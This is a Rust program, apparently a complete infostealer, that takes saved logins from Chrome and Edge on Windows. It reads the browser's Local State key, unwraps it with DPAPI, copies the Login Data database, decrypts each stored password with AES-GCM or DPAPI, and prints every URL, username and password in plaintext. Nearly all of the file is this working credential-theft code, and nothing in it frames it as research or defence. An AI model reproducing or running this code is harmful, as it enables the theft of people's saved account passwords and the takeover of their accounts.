use std::env;
use std::fs;
use std::path::Path;
use serde_json::Value;
use base64::{Engine as _, engine::general_purpose};
use aes_gcm::{Aes256Gcm, Key, Nonce};
use aes_gcm::aead::{Aead, KeyInit};
use rusqlite::{Connection, Result as SqlResult};
use windows_sys::Win32::Security::Cryptography::CryptUnprotectData;
use windows_sys::Win32::Foundation::{GetLastError, LocalFree};

#[repr(C)]
pub struct CRYPTOAPI_BLOB {
    pub cbData: u32,
    pub pbData: *mut u8,
}

fn main() {
    let args: Vec<String> = env::args().collect();
    let browser = if args.len() > 1 { args[1].as_str() } else { "all" };

    match browser {
        "chrome" | "all" => steal_chromium("Chrome"),
        "edge" => steal_chromium("Edge"),
        _ => println!("[!] Only 'chrome', 'edge', or 'all' currently supported."),
    }
}

fn steal_chromium(browser_name: &str) {
    println!("[*] Targeting {}...", browser_name);

    let app_data = match env::var("LOCALAPPDATA") {
        Ok(val) => val,
        Err(_) => {
            println!("[!] LOCALAPPDATA environment variable not found.");
            return;
        }
    };

    let profile_path = match browser_name {
        "Chrome" => Path::new(&app_data).join("Google/Chrome/User Data"),
        "Edge" => Path::new(&app_data).join("Microsoft/Edge/User Data"),
        _ => return,
    };

    let local_state_path = profile_path.join("Local State");
    if !local_state_path.exists() {
        println!("[!] Local State not found for {}", browser_name);
        return;
    }

    let master_key = match get_master_key(&local_state_path) {
        Ok(key) => key,
        Err(e) => {
            println!("[!] Failed to get master key: {}", e);
            return;
        }
    };

    let login_data_path = profile_path.join("Default/Login Data");
    
    if !login_data_path.exists() {
        println!("[!] Login Data not found at expected path: {}", login_data_path.display());
        return;
    }

    // Copy DB to temp to avoid locks
    let temp_db = env::var("TEMP").unwrap_or_else(|_| ".".to_string()) + "\\kk_login_data.db";
    if let Err(e) = fs::copy(&login_data_path, &temp_db) {
        println!("[!] Failed to copy database: {}", e);
        return;
    }

    match process_login_db(&temp_db, &master_key) {
        Ok(creds) => {
            println!("[+] Successfully extracted {} credentials.", creds.len());
            for cred in creds {
                println!("[CRED] URL: {} | User: {} | Pass: {}", cred.url, cred.username, cred.password);
            }
        }
        Err(e) => println!("[!] Error processing login DB: {}", e),
    }

    let _ = fs::remove_file(temp_db);
}

struct Credential {
    url: String,
    username: String,
    password: String,
}

fn get_master_key(path: &Path) -> Result<Vec<u8>, String> {
    let content = fs::read_to_string(path).map_err(|e| e.to_string())?;
    let json: Value = serde_json::from_str(&content).map_err(|e| e.to_string())?;
    
    let encrypted_key_b64 = json["os_crypt"]["encrypted_key"]
        .as_str()
        .ok_or("Missing encrypted_key in Local State")?;

    let encrypted_key = general_purpose::STANDARD
        .decode(encrypted_key_b64)
        .map_err(|e| e.to_string())?;

    if encrypted_key.len() < 5 || &encrypted_key[0..5] != b"DPAPI" {
        return Err("Unexpected key format or prefix".to_string());
    }

    let raw_key = &encrypted_key[5..];
    
    unsafe {
        let mut input = CRYPTOAPI_BLOB {
            cbData: raw_key.len() as u32,
            pbData: raw_key.as_ptr() as *mut _,
        };
        let mut output = CRYPTOAPI_BLOB {
            cbData: 0,
            pbData: std::ptr::null_mut(),
        };

        if CryptUnprotectData(&mut input as *mut _ as *mut _, std::ptr::null_mut(), std::ptr::null_mut(), std::ptr::null_mut(), std::ptr::null_mut(), 0, &mut output as *mut _ as *mut _) != 0 {
            let result = std::slice::from_raw_parts(output.pbData, output.cbData as usize).to_vec();
            LocalFree(output.pbData as *mut _);
            Ok(result)
        } else {
            Err(format!("DPAPI CryptUnprotectData failed: {}", GetLastError()))
        }
    }
}

fn process_login_db(db_path: &str, master_key: &[u8]) -> SqlResult<Vec<Credential>> {
    let conn = Connection::open(db_path)?;
    let mut stmt = conn.prepare("SELECT origin_url, username_value, password_value FROM logins")?;
    
    let rows = stmt.query_map([], |row| {
        let url: String = row.get(0)?;
        let username: String = row.get(1)?;
        let encrypted_pass: Vec<u8> = row.get(2)?;
        
        let password = decrypt_password(&encrypted_pass, master_key).unwrap_or_else(|_| "[DECRYPT FAILED]".to_string());
        
        Ok(Credential { url, username, password })
    })?;

    let mut result = Vec::new();
    for row in rows {
        result.push(row?);
    }
    Ok(result)
}

fn decrypt_password(encrypted_blob: &[u8], master_key: &[u8]) -> Result<String, String> {
    if encrypted_blob.len() < 15 {
        return Err("Blob too short".to_string());
    }

    if &encrypted_blob[0..3] == b"v10" {
        let nonce = &encrypted_blob[3..15];
        let ciphertext = &encrypted_blob[15..];

        let cipher = Aes256Gcm::new(Key::<Aes256Gcm>::from_slice(master_key));
        let plaintext = cipher.decrypt(Nonce::from_slice(nonce), ciphertext)
            .map_err(|e| format!("AES decryption failed: {}", e))?;

        Ok(String::from_utf8_lossy(&plaintext).to_string())
    } else {
        unsafe {
            let mut input = CRYPTOAPI_BLOB {
                cbData: encrypted_blob.len() as u32,
                pbData: encrypted_blob.as_ptr() as *mut _,
            };
            let mut output = CRYPTOAPI_BLOB {
                cbData: 0,
                pbData: std::ptr::null_mut(),
            };

            if CryptUnprotectData(&mut input as *mut _ as *mut _, std::ptr::null_mut(), std::ptr::null_mut(), std::ptr::null_mut(), std::ptr::null_mut(), 0, &mut output as *mut _ as *mut _) != 0 {
                let result = String::from_utf8_lossy(std::slice::from_raw_parts(output.pbData, output.cbData as usize)).to_string();
                LocalFree(output.pbData as *mut _);
                Ok(result)
            } else {
                Err(format!("Old DPAPI decryption failed: {}", GetLastError()))
            }
        }
    }
}
